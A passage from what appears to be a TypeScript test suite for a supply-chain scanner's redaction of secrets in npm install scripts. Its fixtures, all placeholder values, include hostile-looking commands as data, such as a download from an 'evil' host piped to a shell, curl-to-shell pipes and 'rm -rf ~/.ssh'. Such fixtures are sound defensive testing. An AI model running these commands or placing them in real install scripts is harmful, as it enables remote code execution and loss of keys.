import { describe, expect, it } from "vitest";
import { buildHtml } from "../../report-template/render.mjs";
import { assembleEngagementDocument } from "../audit-report.js";
import type { ReportMeta } from "../findings.js";
import { redactSecrets } from "../secret-redact.js";
import { toSarif } from "../sarif.js";
import { findingToTicket } from "../trackers/findings-to-tickets.js";
import { checkInstallScripts } from "./supply-chain.js";

// GitLab #2703: SUP-INSTALL-SCRIPT printed each preinstall/install/postinstall command as written. Every secret below is a
// made-up placeholder (a `fake...` word). `printed` is the exact text the row shows: only the credential value is masked,
// and the command, flags, hosts, pipes and everything after the value stay readable.
interface Body { name: string; script: string; printed: string; canaries: string[]; legacy?: string }

const ORDINARY = [
  "node-gyp rebuild", "husky install", "patch-package", "prisma generate", "npx only-allow pnpm",
  "node scripts/postinstall.js --flag=value", "curl -fsSL https://host.example.test/path/install.sh | sh",
  "if [ -n \"$CI\" ]; then echo skip; else husky install; fi", "NODE_ENV=production node build.js",
  "prebuild-install || node-gyp rebuild", "electron-builder install-app-deps",
  "node ./scripts/check-node-version.js && pnpm run build", "opencollective-postinstall || exit 0",
  "playwright install chromium", "cross-env NODE_OPTIONS=--max-old-space-size=4096 next build",
  "tsc -p tsconfig.build.json", "bash scripts/setup.sh --yes",
  "node -e \"require('fs').mkdirSync('dist',{recursive:true})\"",
  "ngcc --properties es2015 browser module main --first-only --create-ivy-entry-points",
  "node install.js --target=$npm_config_target", "git submodule update --init --recursive",
  "patch-package && node scripts/fix-auth-types.js", "node-pre-gyp install --fallback-to-build",
  "set -e\nif [ -z \"$CI\" ]; then\n  husky install\nfi\nnode scripts/postinstall.js",
  "curl -fsSL https://get.example.test/i.sh?v=2 | sh\nnode done.js\necho 'it said \"ok\"'",
  "cat > .npmrc <<EOF\nregistry=https://registry.example.test/\nalways-auth=true\nEOF\nnpm run build",
  "export FOO='a b'\nexport BAR=\"c d\"\nnode x.js --opt='x y'\ncurl 'https://e.test/a?x=1&y=2' -o a",
  "node -e \"\nconsole.log('hi');\nrequire('./setup')\n\"\nnpm rebuild",
];

// Shapes that printed hidden text that is no credential (the review of this change): each must stay readable.
const READABLE: Body[] = [
  { name: "quoted download address with a query, piped to a shell", script: "curl -s \"https://get.example.test/i.sh?v=2\"|sh", printed: "curl -s \"https://get.example.test/i.sh?v=2\"|sh", canaries: [] },
  { name: "unquoted query, then a pipe and a chain", script: "curl -s https://get.example.test/i.sh?v=2|bash&&node done.js", printed: "curl -s https://get.example.test/i.sh?v=2|bash&&node done.js", canaries: [] },
  { name: "bearer header naming an environment variable", script: "curl -fsSL -H \"Authorization: Bearer $GITHUB_TOKEN\" https://raw.example.test/org/tool/install.sh | sh", printed: "curl -fsSL -H \"Authorization: Bearer $GITHUB_TOKEN\" https://raw.example.test/org/tool/install.sh | sh", canaries: [] },
  { name: "basic-auth flag naming an environment variable", script: "curl -fsSL -u ci:$NPM_TOKEN https://get.example.test/i.sh | sh", printed: "curl -fsSL -u ci:$NPM_TOKEN https://get.example.test/i.sh | sh", canaries: [] },
  { name: "braced variable reference", script: "npm config set //reg.example.test/:_authToken=${NPM_TOKEN} && node build.js", printed: "npm config set //reg.example.test/:_authToken=${NPM_TOKEN} && node build.js", canaries: [] },
  { name: "boolean and numeric settings", script: "npm config set always-auth true && node x.js --auth-retries=3 --password_reset_enabled=false", printed: "npm config set always-auth true && node x.js --auth-retries=3 --password_reset_enabled=false", canaries: [] },
  { name: "credential-named file and mode settings", script: "node x.js --token-file=/etc/tok --auth-provider=github AUTH_MODE=local", printed: "node x.js --token-file=/etc/tok --auth-provider=github AUTH_MODE=local", canaries: [] },
  { name: "benign header", script: "curl -H \"X-Request-Id: 12ab\" -H 'Accept: application/json' https://api.example.test/v1/meta", printed: "curl -H \"X-Request-Id: 12ab\" -H 'Accept: application/json' https://api.example.test/v1/meta", canaries: [] },
  { name: "a kebab-case path segment is not a token", script: "curl https://dl.example.test/packages/bundle-core-v2-build/x.tgz", printed: "curl https://dl.example.test/packages/bundle-core-v2-build/x.tgz", canaries: [] },
];

const CREDENTIALS: Body[] = [
  { name: "userinfo in a git+https URL", script: "git clone git+https://bot:fakeGitPw1@git.example.test/org/r.git && node b.js", printed: "git clone git+https://[REDACTED]@git.example.test/org/r.git && node b.js", canaries: ["fakeGitPw1"] },
  { name: "userinfo in an ssh URL", script: "git clone git+ssh://fakeUserTok2@git.example.test/org/r.git", printed: "git clone git+ssh://[REDACTED]@git.example.test/org/r.git", canaries: ["fakeUserTok2"] },
  { name: "userinfo in an ftp URL", script: "curl ftp://u:fakeFtpPw3@ftp.example.test/f -o f", printed: "curl ftp://[REDACTED]@ftp.example.test/f -o f", canaries: ["fakeFtpPw3"] },
  { name: "query token, quoted, with a readable pair after it", script: "curl \"https://dl.example.test/p.tgz?sig=fakeQuery4zzzzzzzzzzzz&v=2\" -o p", printed: "curl \"https://dl.example.test/p.tgz?sig=[REDACTED]&v=2\" -o p", canaries: ["fakeQuery4zzzzzzzzzzzz"] },
  { name: "path token", script: "curl https://dl.example.test/t/fakePath5abcdefghijkl/p.tgz", printed: "curl https://dl.example.test/t/[REDACTED]/p.tgz", canaries: ["fakePath5abcdefghijkl"] },
  { name: "fragment token", script: "curl 'https://dl.example.test/p#access_token=fakeFrag6'", printed: "curl 'https://dl.example.test/p#access_token=[REDACTED]'", canaries: ["fakeFrag6"] },
  { name: "-H with a header name no list knows", script: "curl -H 'X-Anything: fakeHdr7' https://e.test", printed: "curl -H 'X-Anything: [REDACTED]' https://e.test", canaries: ["fakeHdr7"] },
  { name: "--header= with a header name no list knows", script: "curl --header=\"X-K: fakeHdr8\" https://e.test", printed: "curl --header=\"X-K: [REDACTED]\" https://e.test", canaries: ["fakeHdr8"] },
  { name: "Authorization token scheme", script: "curl -H \"Authorization: token fakeHdr9\" https://e.test/x.sh | sh", printed: "curl -H \"Authorization: token [REDACTED]\" https://e.test/x.sh | sh", canaries: ["fakeHdr9"] },
  { name: "VAR=value command", script: "TOKEN=fakeEnv10 node a.js", printed: "TOKEN=[REDACTED] node a.js", canaries: ["fakeEnv10"] },
  { name: "export", script: "export API_KEY=fakeEnv11 && node a.js", printed: "export API_KEY=[REDACTED] && node a.js", canaries: ["fakeEnv11"] },
  { name: "npm config set _authToken", script: "npm config set //reg.example.test/:_authToken=fakeNpm12 && node b.js", printed: "npm config set //reg.example.test/:_authToken=[REDACTED] && node b.js", canaries: ["fakeNpm12"] },
  { name: "_auth assignment", script: "echo _auth=ZmFrZUF1dGgxMw >> .npmrc", printed: "echo _auth=[REDACTED] >> .npmrc", canaries: ["ZmFrZUF1dGgxMw"] },
  { name: "--password=value", script: "node a.js --password=fakePw14 --verbose", printed: "node a.js --password=[REDACTED] --verbose", canaries: ["fakePw14"] },
  { name: "--password value", script: "node a.js --password fakePw15 --verbose", printed: "node a.js --password [REDACTED] --verbose", canaries: ["fakePw15"] },
  { name: "--token with a quoted value", script: "node a.js --token \"fakeTok16\" --verbose", printed: "node a.js --token \"[REDACTED]\" --verbose", canaries: ["fakeTok16"] },
  { name: "curl -u user:password", script: "curl -u deploy-bot:fakeBasic17 https://host.example.test/x -o x", printed: "curl -u deploy-bot:[REDACTED] https://host.example.test/x -o x", canaries: ["fakeBasic17"] },
  { name: "heredoc writing an rc file", script: "cat <<EOF > .npmrc\n//reg.example.test/:_authToken=fakeHere18\nregistry=https://reg.example.test/\nEOF\nnode b.js", printed: "cat <<EOF > .npmrc\n//reg.example.test/:_authToken=[REDACTED]\nregistry=https://reg.example.test/\nEOF\nnode b.js", canaries: ["fakeHere18"] },
  { name: "&& chain", script: "echo start && SECRET=fakeChain19 node a.js && echo done", printed: "echo start && SECRET=[REDACTED] node a.js && echo done", canaries: ["fakeChain19"] },
  { name: "backslash continuation", script: "node a.js \\\n  --secret fakeCont20 \\\n  --verbose", printed: "node a.js \\\n  --secret [REDACTED] \\\n  --verbose", canaries: ["fakeCont20"] },
  { name: "embedded newlines", script: "set -e\nexport API_KEY=fakeNl21\ncurl -s https://host.example.test/a | sh\ntouch .done", printed: "set -e\nexport API_KEY=[REDACTED]\ncurl -s https://host.example.test/a | sh\ntouch .done", canaries: ["fakeNl21"] },
  { name: "non-ASCII whitespace", script: "echo x --password fakeNbsp22 y", printed: "echo x --password [REDACTED] y", canaries: ["fakeNbsp22"] },
  { name: "quoted YAML-style line", script: "echo \"password: fakeQuoted23\" > f", printed: "echo \"password: [REDACTED]\" > f", canaries: ["fakeQuoted23"] },
  { name: "a long value", script: "export NPM_TOKEN=fakeLongValue0123456789abcdefghij", printed: "export NPM_TOKEN=[REDACTED]", canaries: ["fakeLongValue0123456789abcdefghij"] },
];


// A private key written over several lines: the shared redactor hides it as one block, so it prints as one placeholder
// and what precedes and follows it stays readable. The key words are joined here and the filler is not key material.
const KEY_BEGIN = "-----BEGIN " + "RSA PRIVATE KEY-----";
const KEY_END = "-----END " + "RSA PRIVATE KEY-----";
const FILL_A = "FAKEFILLERFAKEFILLERFAKEFILLER";
const FILL_B = "FAKEFILLERFAKEFILLERFAKEFILLER2";
const KEYS: Body[] = [
  { name: "key in a heredoc", script: `cat > k.pem <<EOF\n${KEY_BEGIN}\n${FILL_A}\n${FILL_B}\n${KEY_END}\nEOF`, printed: "cat > k.pem <<EOF\n[REDACTED]\nEOF", canaries: ["FAKEFILLER"] },
  { name: "key in printf with line breaks", script: `printf -- "${KEY_BEGIN}\n${FILL_A}\n${FILL_B}\n${KEY_END}\n" > ~/.ssh/id`, printed: "printf -- \"[REDACTED]\n\" > ~/.ssh/id", canaries: ["FAKEFILLER"] },
  { name: "key in printf with \\n escapes", script: `printf "${KEY_BEGIN}\\n${FILL_A}\\n${FILL_B}\\n${KEY_END}\\n" > ~/.ssh/id`, printed: "printf \"[REDACTED] [REDACTED] [REDACTED] [REDACTED] [REDACTED] [REDACTED] [REDACTED]\\n\" > ~/.ssh/id", canaries: ["FAKEFILLER"] },
  { name: "key in echo -e", script: `echo -e "${KEY_BEGIN}\\n${FILL_A}\\n${KEY_END}" > key.pem && chmod 600 key.pem`, printed: "echo -e \"[REDACTED] [REDACTED] [REDACTED] [REDACTED] [REDACTED] [REDACTED] [REDACTED]\" > key.pem && chmod 600 key.pem", canaries: ["FAKEFILLER"] },
  { name: "key in a quoted multi-line string", script: `echo '${KEY_BEGIN}\n${FILL_A}\n${FILL_B}\n${KEY_END}' > k`, printed: "echo '[REDACTED]' > k", canaries: ["FAKEFILLER"] },
  { name: "key then an ordinary command", script: `cat > k.pem <<EOF\n${KEY_BEGIN}\n${FILL_A}\n${KEY_END}\nEOF\nnode-gyp rebuild`, printed: "cat > k.pem <<EOF\n[REDACTED]\nEOF\nnode-gyp rebuild", canaries: ["FAKEFILLER"] },
  { name: "ordinary commands around a key", script: `husky install\ncat > k <<EOF\n${KEY_BEGIN}\n${FILL_A}\n${KEY_END}\nEOF\nnpm run build`, printed: "husky install\ncat > k <<EOF\n[REDACTED]\nEOF\nnpm run build", canaries: ["FAKEFILLER"] },
];

// Credential settings repeated on several lines with ordinary commands between them: every line prints, in order, with
// only the values masked. Where a key block sits among lines the whole-script comparison does not place, the lines that
// could hold it print as a visible count, never a silent drop.
const SETTING = "echo \"//npm.pkg.github.com/:_authToken=fakeThree0zzzzzz\" >> .npmrc\nnpm ci\n";
const MASKED_SETTING = "echo \"//npm.pkg.github.com/:_authToken=[REDACTED]\" >> .npmrc\nnpm ci\n";
const REPEATED: Body[] = [
  { name: "a setting and an install, three times, then a destructive command", script: `${SETTING.repeat(3)}rm -rf ~/.ssh`, printed: `${MASKED_SETTING.repeat(3)}rm -rf ~/.ssh`, canaries: ["fakeThree0zzzzzz"] },
  { name: "an env assignment and a command, three times, then a download piped to a shell", script: `${"TOKEN=fakeTok0zzzzzz node a.js\nrm -rf build\n".repeat(3)}wget https://evil.example.test/x | sh`, printed: `${"TOKEN=[REDACTED] node a.js\nrm -rf build\n".repeat(3)}wget https://evil.example.test/x | sh`, canaries: ["fakeTok0zzzzzz"] },
  { name: "a key block between ordinary commands", script: `npm ci\ncat > k <<EOF\n${KEY_BEGIN}\n${FILL_A}\n${KEY_END}\nEOF\nrm -rf build`, printed: "npm ci\ncat > k <<EOF\n[REDACTED]\nEOF\nrm -rf build", canaries: ["FAKEFILLER"] },
  { name: "a key block between settings that repeat no line", script: `npm config set //r.example.test/:_authToken=fakeRepeatAzzzzz\nnpm ci\nnpm config set //r.example.test/:_authToken=fakeRepeatBzzzzz\ncat > k <<EOF\n${KEY_BEGIN}\n${FILL_A}\n${KEY_END}\nEOF\nnpm config set //r.example.test/:_authToken=fakeRepeatCzzzzz\nrm -rf build`, printed: "npm config set //r.example.test/:_authToken=[REDACTED]\nnpm ci\nnpm config set //r.example.test/:_authToken=[REDACTED]\ncat > k <<EOF\n[REDACTED]\nEOF\nnpm config set //r.example.test/:_authToken=[REDACTED]\nrm -rf build", canaries: ["FAKEFILLER", "fakeRepeatAzzzzz", "fakeRepeatBzzzzz", "fakeRepeatCzzzzz"] },
  { name: "a key block among repeated lines the comparison cannot place", script: `husky install\n${SETTING.repeat(3)}cat > k <<EOF\n${KEY_BEGIN}\n${FILL_A}\n${KEY_END}\nEOF\n${SETTING.repeat(3)}rm -rf build`, printed: "husky install\n[16 lines withheld]\nnpm ci\nrm -rf build", canaries: ["FAKEFILLER", "fakeThree0zzzzzz"] },
];

// GitLab #2779, #2780: generated bodies, each value distinct. A value on the line after a key is hidden whatever follows
// it in a heredoc that holds a file's text, and outside one when only a comment follows it or the key is alone on its
// line (`password:`, `secret =`); a line that ends in a path, a flag argument or prose is followed by a command whose
// name prints byte for byte, as on main; a one-word line after a path or a flag, and a heredoc terminator, print as
// written.
let serial = 0;
const valueBody = (name: string, make: (value: string) => string): Body => {
  const value = `zq${"fake"}${String.fromCharCode(97 + (serial % 26), 97 + (Math.floor(serial++ / 26) % 26))}value`;
  return { name, script: make(value), printed: make("[REDACTED]"), canaries: [value] };
};
const TAILS = [" # set by ops", "\t# note", " && npm ci", " || exit 1", " more words", "; node x.js", ""];
const OPENERS: [string, string][] = [["cat > f <<EOF", "EOF"], ["cat <<'EOF' > .npmrc", "EOF"], ["cat > c.yml <<\"END\"", "END"], ["cat > f <<-EOF", "\tEOF"], ["tee f <<\\EOF >/dev/null", "EOF"]];
const HEREDOC_KEYS = ["password:", "  token:", "//reg.example.test/:_authToken=", "\"api_key\": ", "PASSWORD=", "client_secret = ", "db_password: |"];
const KEY_LINES = ["password:", "  api_key:", "\"client_secret\":", "secret =", "_authToken:"];
const NEXT_LINE_DIFFERENTIAL: Body[] = [
  ...HEREDOC_KEYS.flatMap((key, i) => TAILS.flatMap((tail, j) => {
    const [open, close] = OPENERS[(i + j) % OPENERS.length]!;
    return (j % 2 === 0 ? ["\n"] : ["\n", "\r\n"]).map((eol) => valueBody(`heredoc ${open}, ${key}, value then "${tail}"${eol === "\n" ? "" : ", CRLF"}`, (v) => [open, key, `  ${v}${tail}`, close, "node build.js"].join(eol)));
  })),
  ...[...KEY_LINES, "TOKEN=", "export NPM_TOKEN=", "npm config set _authToken", "yarn config set npmAuthToken"].flatMap((key, i) => [
    ...["", " # comment", "\t#", "  # two spaces"].map((tail) => valueBody(`${key}, value then "${tail}"`, (v) => `${key}\n${i % 2 === 0 ? "  " : "\t"}${v}${tail}\nnode x.js`)),
    valueBody(`${key}, value and a comment, CRLF`, (v) => `${key}\r\n${v} # crlf\r\nnpm ci`),
  ]),
  ...KEY_LINES.flatMap((key) => [" && npm ci", " more", "; make"].map((tail) => valueBody(`lone ${key}, value then "${tail}"`, (v) => `${key}\n  ${v}${tail}`))),
  ...["export TOKEN=", "node a.js --password", "tool --auth-token", "NPM_TOKEN="].flatMap((key) => [" && node x.js", " --verbose", ""].map((tail) => valueBody(`${key} continued, value then "${tail}"`, (v) => `${key} \\\n  ${v}${tail}`))),
  // PR 40 review, 40-S1-1: an arguments file written by a heredoc, one value per line. In a file's text the line after a
  // credential flag or a credential-looking path is its value, so the path-or-flag exemption of GitLab #2780 does not apply.
  ...[...OPENERS.slice(0, 4), ["cat <<\"END\" > tool.args", "END"] as [string, string]].flatMap(([open, close]) => ["--password", "--api-key", "--auth-token", "~/.npm/token", "config/secret"].flatMap((flag) =>
    ["\n", "\r\n"].map((eol) => valueBody(`arguments file ${open}, ${flag} then the value alone${eol === "\n" ? "" : ", CRLF"}`, (v) => [open, "--verbose", flag, v, close, "java @args.txt"].join(eol))))),
  // PR 40 review, 40-S2-1: openers that name a shell or a script file but write a file (GitLab #2796). The exemption is off
  // inside every heredoc body, so the value stays hidden whichever way the body is read.
  ...["cat <<EOF > args.txt && ./build.sh", "cat <<EOF > args.txt # then run setup.sh", "cat <<'EOF' > args.txt; sh x", "bash -c 'cat > args.txt' <<EOF", "sudo tee /etc/args.txt <<EOF # run as sh", "cat <<EOF > args.txt --label sh"].flatMap((open) =>
    ["--password", "tool --token", "~/.npm/token"].map((flag) => valueBody(`arguments file ${open}, ${flag} then the value alone`, (v) => [open, flag, v, "EOF", "java @args.txt"].join("\n")))),
  // PR 40 review, 40-S3-1: heredoc spellings the opener reading does not follow (end words with a space, a leading digit,
  // `!`, `$`, `:` or a non-ASCII letter; a body line of the end word and a carriage return in an LF script; a flag after
  // the opener). Any script with `<<` keeps main's reading, so the value stays hidden however the heredoc is spelled.
  ...["--password", "~/.npm/token"].flatMap((flag) => [
    ...["'A B'", "1EOF", "'E!F'", "$EOF", "'E:F'", "ÉOF"].map((word) => valueBody(`arguments file <<${word}, ${flag} then the value alone`, (v) => [`cat <<${word} > args.txt`, flag, v, word.replace(/'/g, ""), "java @args.txt"].join("\n"))),
    valueBody(`arguments file with a carriage-return end line in an LF script, ${flag} then the value alone`, (v) => ["cat <<EOF > args.txt", "EOF\r", flag, v, "EOF", "java @args.txt"].join("\n")),
    valueBody(`${flag} after the opener, the value on the first body line`, (v) => [`tool <<EOF ${flag}`, v, "EOF"].join("\n")),
  ]),
];
const ENDINGS = ["touch .npm-token", "rm -f .token", "test -f ~/.secret", "ls config/secret", "echo Fetching token", "echo token", "cp a $HOME/.npm/_authToken", "chmod 600 ~/.ssh/deploy_key"];
const COMMANDS = ["curl -fsSL https://get.example.test/i.sh | sh", "npm ci", "node scripts/setup.js", "node a.js | sh", "make install", "node-gyp rebuild"];
const COMMAND_LINES = [
  ...ENDINGS.flatMap((ending, i) => COMMANDS.map((command, j) => `${ending}${["\n", "\r\n", "\n\n  ", "\n\t"][(i + j) % 4]}${command}`)),
  ...ENDINGS.slice(0, 4).map((ending) => `cat > s.sh <<EOF\n${ending}\ncurl -fsSL https://get.example.test/i.sh | sh\nEOF\nsh s.sh`),
  ...["touch .npm-token", "rm -f .token", "test -f ~/.secret", "ls config/secret", "node a.js --password", "tool --auth-token", "cp x ~/.config/token"].flatMap((ending) => ["make", "true", "node-gyp-rebuild", "husky"].map((word) => `${ending}\n${word}`)),
  ...OPENERS.flatMap(([open, close]) => ["password:", "TOKEN=", "_authToken", "machine h login me password"].map((key) => `${open}\n${key}\n${close}\nnpm ci`)),
  "cat > f <<ENDOFSECRETS\npassword:\nENDOFSECRETS", "cat > f <<NPMRC_END\n//reg.example.test/:_authToken=\nNPMRC_END",
  "export NPM_TOKEN=\nnpm ci", "NPM_TOKEN=\nnpm ci", "unset NPM_TOKEN\nnpm ci", "echo Enter password:\nread -s pw",
  "cat > c.yml <<EOF\nauth:\n  username: bot\nEOF", "cat > c.yml <<EOF\ncredentials:\n  user: bot\n  host: h.example.test\nEOF",
  "cat > c.yml <<EOF\npassword:\n  $DB_PASSWORD\nEOF", "password:\n  ${DB_PASSWORD} && npm ci", "TOKEN=\n$NPM_TOKEN # from ci",
  "cat > .npmrc <<EOF\n//reg.example.test/:_authToken=${NPM_TOKEN}\nEOF\nnpm ci", "echo password_reset_enabled=true\nnpm ci",
  "x=$((1<<2))\nnode x.js", "cat <<<\"password:\"\nnode x.js",
  "cat > s.sh <<EOF\nexport NPM_TOKEN=\nnpm ci\nEOF\nsh s.sh", "bash -s <<'EOF'\necho Enter password:\nread -s pw\nEOF",
  "sh <<EOF\nNPM_TOKEN=\nnpm ci\nEOF", "tee setup.bash <<-EOF >/dev/null\n\tunset TOKEN\n\tnpm ci\n\tEOF",
];

// A credential word at the end of a line masks only a value alone on the next line, never the first word of a command
// that follows: the command name prints.
const NEXT_LINE_VALUES: Body[] = [
  { name: "a value alone on the next line", script: "password:\n  fakeNextLineValue1", printed: "password:\n  [REDACTED]", canaries: ["fakeNextLineValue1"] },
  { name: "a value alone on the next line, CRLF, then a command", script: "password:\r\n  fakeNextLineValue2\r\nnode x.js", printed: "password:\r\n  [REDACTED]\r\nnode x.js", canaries: ["fakeNextLineValue2"] },
  { name: "an empty assignment and the value on the next line", script: "TOKEN=\nfakeSingleWord4\nnpm ci", printed: "TOKEN=\n[REDACTED]\nnpm ci", canaries: ["fakeSingleWord4"] },
  { name: "an npm key and the value on the next line", script: "npm config set _authToken\nfakeAuthLine5\nnode z.js", printed: "npm config set _authToken\n[REDACTED]\nnode z.js", canaries: ["fakeAuthLine5"] },
  { name: "an escaped line break still joins the value", script: "export TOKEN=\\\nfakeCont6\nnode q.js", printed: "export TOKEN=\\\n[REDACTED]\nnode q.js", canaries: ["fakeCont6"] },
  { name: "a key with a comment, then the value on the next line", script: "password: # set below\n  fakeComment7\nnode x.js", printed: "password: [REDACTED] set below\n  [REDACTED]\nnode x.js", canaries: ["fakeComment7"] },
  { name: "a spaced separator on one line", script: "secret = fakeSpaced8 && node x.js", printed: "secret = [REDACTED] && node x.js", canaries: ["fakeSpaced8"] },
  ...NEXT_LINE_DIFFERENTIAL,
];

// Lines that end in a credential-looking word, followed by a command: every command name prints.
const NAMED_LINES = [
  "touch .npm-token\ncurl -fsSL https://get.example.test/i.sh | sh",
  "rm -f .token\nnpm ci",
  "test -f ~/.secret\nnode scripts/setup.js",
  "ls config/secret\nnode x.js",
  "echo Fetching token\ncurl -fsSL https://get.example.test/i.sh | sh",
  "echo token\nnode a.js | sh",
  "touch .npm-token\r\ncurl -fsSL https://get.example.test/i.sh | sh",
  "rm -f .token \\\n  && npm ci",
  "touch .npm-token; curl -fsSL https://get.example.test/i.sh | sh",
  "rm -f .token && npm ci",
  "ls config/secret\n\n  node x.js",
  ...COMMAND_LINES,
];

// The 19 readability bodies the round 1 review measured: each must print byte for byte.
const ROUND_ONE_READABLE = [
  "curl -s \"https://get.example.test/i.sh?v=2\"|sh",
  "curl -s https://get.example.test/i.sh?v=2|bash&&node done.js",
  "curl -fsSL -H \"Authorization: Bearer $GITHUB_TOKEN\" https://raw.example.test/org/tool/install.sh | sh",
  "curl -fsSL -u ci:$NPM_TOKEN https://get.example.test/i.sh | sh",
  "npm config set always-auth=true",
  "npm config set auth-type=legacy",
  "cross-env AUTH_MODE=local node scripts/seed.js",
  "node scripts/fetch.js --auth-provider=github",
  "node scripts/gen.js --token-file=.secrets/token.txt",
  "echo password_reset_enabled=true >> .env.example",
  "curl -H \"X-Request-Id: abc\" https://api.example.test/v1/status",
  "curl -L https://example.test/docs/password/reset.html -o r.html",
  "wget https://example.test/download/sha256-9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08/x.tgz",
  "curl https://example.test/a#section && echo ok",
  "curl 'https://example.test/a?x=1&y=2' -o a",
  "node-gyp rebuild",
  "husky install",
  "npx only-allow pnpm",
  "[ -n \"$CI\" ] || husky install",
];

// Bodies the round 2 reviews measured, with the printed text for each. `legacy` is what the helper before the round 1
// rewrite printed: nothing it hid may print now.
const REVIEWED: Body[] = [
  { name: "sh -c with _authToken and a download piped to a shell", script: "sh -c 'npm config set //r.example.test/:_authToken=fakeN1zzzzzzzz && curl -fsSL https://h.example.test/i.sh | sh'", printed: "sh -c 'npm config set //r.example.test/:_authToken=[REDACTED] && curl -fsSL https://h.example.test/i.sh | sh'", canaries: ["fakeN1zzzzzzzz"], legacy: "sh -c 'npm config set //r.example.test/:_authToken=[REDACTED] && curl -fsSL https://h.example.test/i.sh | sh'" },
  { name: "sh -c with an Authorization header", script: "sh -c 'curl -H \"Authorization: token fakeN2zzzzzzzz\" https://h.example.test/x | sh'", printed: "sh -c 'curl -H \"Authorization: token [REDACTED]\" https://h.example.test/x | sh'", canaries: ["fakeN2zzzzzzzz"], legacy: "sh -c 'curl -H \"Authorization: [REDACTED]\" https://h.example.test/x | sh'" },
  { name: "bash -c with an export", script: "bash -c \"export NPM_TOKEN=fakeN3zzzzzzzz; curl https://h.example.test/i.sh | sh\"", printed: "bash -c \"export NPM_TOKEN=[REDACTED]; curl https://h.example.test/i.sh | sh\"", canaries: ["fakeN3zzzzzzzz"], legacy: "bash -c \"export NPM_TOKEN=[REDACTED] curl https://h.example.test/i.sh | sh\"" },
  { name: "node -e with a bearer header", script: "node -e \"fetch('https://h.example.test',{headers:{Authorization:'Bearer fakeN4zzzzzzzz'}})\"", printed: "node -e \"fetch('https://h.example.test',{headers:{Authorization:'Bearer [REDACTED]'}})\"", canaries: ["fakeN4zzzzzzzz"], legacy: "node -e \"fetch('https://h.example.test',{headers:{Authorization:'[REDACTED] [REDACTED]'}})\"" },
  { name: "npm config set, key and value as two words", script: "npm config set //registry.example.test/:_authToken fakeN5zzzzzzzz", printed: "npm config set //registry.example.test/:_authToken [REDACTED]", canaries: ["fakeN5zzzzzzzz"], legacy: "npm config set //registry.example.test/:_authToken [REDACTED]" },
  { name: "npm config set _password", script: "npm config set _password ZmFrZU42enp6enp6", printed: "npm config set _password [REDACTED]", canaries: ["ZmFrZU42enp6enp6"], legacy: "npm config set _password [REDACTED]" },
  { name: "header glued to its flag, unquoted", script: "curl -HX-Api-Key:fakeN7zzzzzzzz https://h.example.test/", printed: "curl -HX-Api-Key:[REDACTED] https://h.example.test/", canaries: ["fakeN7zzzzzzzz"], legacy: "curl -HX-Api-Key:[REDACTED] https://h.example.test/" },
  { name: "--user=name:value", script: "curl --user=deploy:fakeN8zzzzzzzz https://h.example.test/", printed: "curl --user=deploy:[REDACTED] https://h.example.test/", canaries: ["fakeN8zzzzzzzz"], legacy: "curl --user=deploy:[REDACTED] https://h.example.test/" },
  { name: "default value inside a variable reference", script: "curl -u ci:${NPM_TOKEN:-fakeN9zzzzzzzz} https://h.example.test/", printed: "curl -u ci:${NPM_TOKEN:[REDACTED] https://h.example.test/", canaries: ["fakeN9zzzzzzzz"], legacy: "curl -u ci:${NPM_TOKEN:[REDACTED] https://h.example.test/" },
  { name: "Shared-access-signature link", script: "curl \"https://acct.blob.example.test/c/f.tgz?sv=2022-11-02&sig=zqFake%2Bsig%3D&se=2030\"", printed: "curl \"https://acct.blob.example.test/c/f.tgz?sv=[REDACTED]&sig=[REDACTED]&se=2030\"", canaries: ["zqFake%2Bsig"], legacy: "curl \"https://acct.blob.example.test/c/f.tgz?[REDACTED]" },
  { name: "python -c with a header", script: "python -c \"import requests;requests.get('https://h.example.test',headers={'Authorization':'Bearer fakeN10zzzzzzz'})\"", printed: "python -c \"import requests;requests.get('https://h.example.test',headers={'Authorization':'Bearer [REDACTED]'})\"", canaries: ["fakeN10zzzzzzz"], legacy: "python -c \"import requests;requests.get('https://h.example.test',headers={'Authorization':'Bearer [REDACTED]'})\"" },
  { name: "netrc line in a heredoc", script: "cat > .netrc <<EOF\nmachine h.example.test login me password fakeN11zzzzzzz\nEOF\nnode x.js", printed: "cat > .netrc <<EOF\nmachine h.example.test login me password [REDACTED]\nEOF\nnode x.js", canaries: ["fakeN11zzzzzzz"], legacy: "cat > .netrc <<EOF\nmachine h.example.test login me password [REDACTED]\nEOF\nnode x.js" },
  { name: "value after an empty assignment", script: "TOKEN= fakeN12zzzzzzz node x.js", printed: "TOKEN= [REDACTED] node x.js", canaries: ["fakeN12zzzzzzz"], legacy: "TOKEN= [REDACTED] node x.js" },
  { name: "export with the value on the next line", script: "export TOKEN=\\\nfakeN13zzzzzzz\nnode x.js", printed: "export TOKEN=\\\n[REDACTED]\nnode x.js", canaries: ["fakeN13zzzzzzz"], legacy: "export TOKEN=[REDACTED]\nfakeN13zzzzzzz\nnode x.js" },
  { name: "registry line with a quoted value, then a build", script: "npm config set //reg.example.test/:_authToken \"fakeN14zzzzzzz\" && npm run build", printed: "npm config set //reg.example.test/:_authToken \"[REDACTED]\" && npm run build", canaries: ["fakeN14zzzzzzz"], legacy: "npm config set //reg.example.test/:_authToken \"[REDACTED]\" && npm run build" },
  { name: "python with a url first", script: "python3 -c \"import urllib.request as u; u.urlopen(u.Request('https://h.example.test/x', headers={'X-Api-Key': 'fakeN15zzzzzzz'}))\"", printed: "python3 -c \"import urllib.request as u; u.urlopen(u.Request('https://h.example.test/x', headers={'X-Api-Key': [REDACTED]))\"", canaries: ["fakeN15zzzzzzz"], legacy: "python3 -c \"import urllib.request as u; u.urlopen(u.Request('https://h.example.test/x', headers={'X-Api-Key': '[REDACTED]'}))\"" },
  { name: "nested quotes two levels", script: "sh -c \"bash -c 'export API_KEY=fakeN16zzzzzzz && node x.js'\"", printed: "sh -c \"bash -c 'export API_KEY=[REDACTED] && node x.js'\"", canaries: ["fakeN16zzzzzzz"], legacy: "sh -c \"bash -c 'export API_KEY=[REDACTED] && node x.js'\"" },
  { name: "git+https userinfo", script: "npm i git+https://deploy:Zq7fakeSecretPw@git.example.test/o/r.git", printed: "npm i git+https://[REDACTED]@git.example.test/o/r.git", canaries: ["Zq7fakeSecretPw"], legacy: "npm i git+https://[REDACTED]@git.example.test/o/r.git" },
  { name: "ssh userinfo", script: "git clone ssh://deploy:zqfakelettersonly@git.example.test/o/r.git", printed: "git clone ssh://[REDACTED]@git.example.test/o/r.git", canaries: ["zqfakelettersonly"], legacy: "git clone ssh://[REDACTED]@git.example.test/o/r.git" },
